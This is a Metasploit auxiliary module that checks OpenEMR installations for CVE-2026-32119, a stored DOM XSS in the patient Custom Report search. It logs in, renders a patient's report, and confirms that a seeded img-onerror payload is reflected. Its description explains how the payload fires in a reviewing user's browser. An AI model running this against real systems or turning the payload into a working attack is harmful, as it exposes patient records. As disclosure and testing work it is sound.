##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Custom Report Search DOM XSS (SearchHighlight)',
        'Description' => %q{
          DOM-based XSS (CWE-79) in the OpenEMR patient Custom Report prior to 8.0.0.1. Stored
          encounter-form fields are rendered into interface/patient_file/report/custom_report.php
          HTML-encoded (via text()), so they are inert in the server response. However the report's
          client-side search (custom_report.js doSearch -> library/js/SearchHighlight.js) walks the
          report DOM and, for every text node that matches the search term, REBUILDS the node with
          jQuery `$("<span>"+newtext+"</span>")`. Because a DOM text node's .data is already
          entity-decoded, the rebuild re-parses the field content as live HTML, so a stored value
          like `TERM<img src=x onerror=...>` executes in the reviewing user's browser the moment
          they search for TERM. This module confirms the HTTP-observable precondition: it logs in,
          binds the session to the patient, renders the custom report, and verifies the stored marker
          is reflected into the searchable report region while the vulnerable SearchHighlight.js is
          loaded. Execution of the benign marker was additionally confirmed in headless Chromium
          (window flag set via the img onerror after the client search runs). Read-only; a pre-seeded
          throwaway fixture is used.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-32119']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient id the seeded fixture belongs to', 1001]),
        OptString.new('FORMKEY', [true, 'custom_report form key formdir_formid (e.g. eye_mag_993001)', '']),
        OptInt.new('ENCOUNTER', [true, 'Encounter id of the seeded form', 1]),
        OptString.new('SEARCHTERM', [true, 'Benign search term the stored payload is prefixed with', 'AMNDRSRCH'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] }
    )

    # custom_report renders via GET when query params are present ($ar = $_GET)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'report', 'custom_report.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], datastore['FORMKEY'] => datastore['ENCOUNTER'].to_s }
    )
    unless res
      print_error('No response from custom_report.php')
      return
    end

    body = res.body.to_s
    term = datastore['SEARCHTERM']
    # the payload is escaped by the server: TERM followed by an entity-encoded <img ... onerror ...>
    reflected = body.include?(term) &&
                body.match?(/#{Regexp.escape(term)}\s*&lt;img[^&]*onerror/i)
    sink_loaded = body.include?('SearchHighlight.js')
    searchable = body.include?('search_div_') || body.include?('report_search_div')

    print_status("GET custom_report.php (pid=#{datastore['PID']}, #{datastore['FORMKEY']}=#{datastore['ENCOUNTER']}) -> HTTP #{res.code}, len=#{body.length}")
    print_status("escaped payload in searchable region=#{reflected}, SearchHighlight.js loaded=#{sink_loaded}, search region present=#{searchable}")

    if reflected && sink_loaded && searchable
      print_good('CVE-2026-32119 confirmed - the stored field is reflected (entity-encoded) into ' \
                 'the Custom Report search region and the vulnerable SearchHighlight.js is loaded. ' \
                 'Searching for the term re-parses the text node as HTML -> DOM XSS (benign marker ' \
                 'execution verified in headless Chromium).')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'custom_report SearchHighlight DOM XSS precondition')
    else
      print_error('Not confirmed (payload not reflected in searchable region, or SearchHighlight.js absent/patched)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
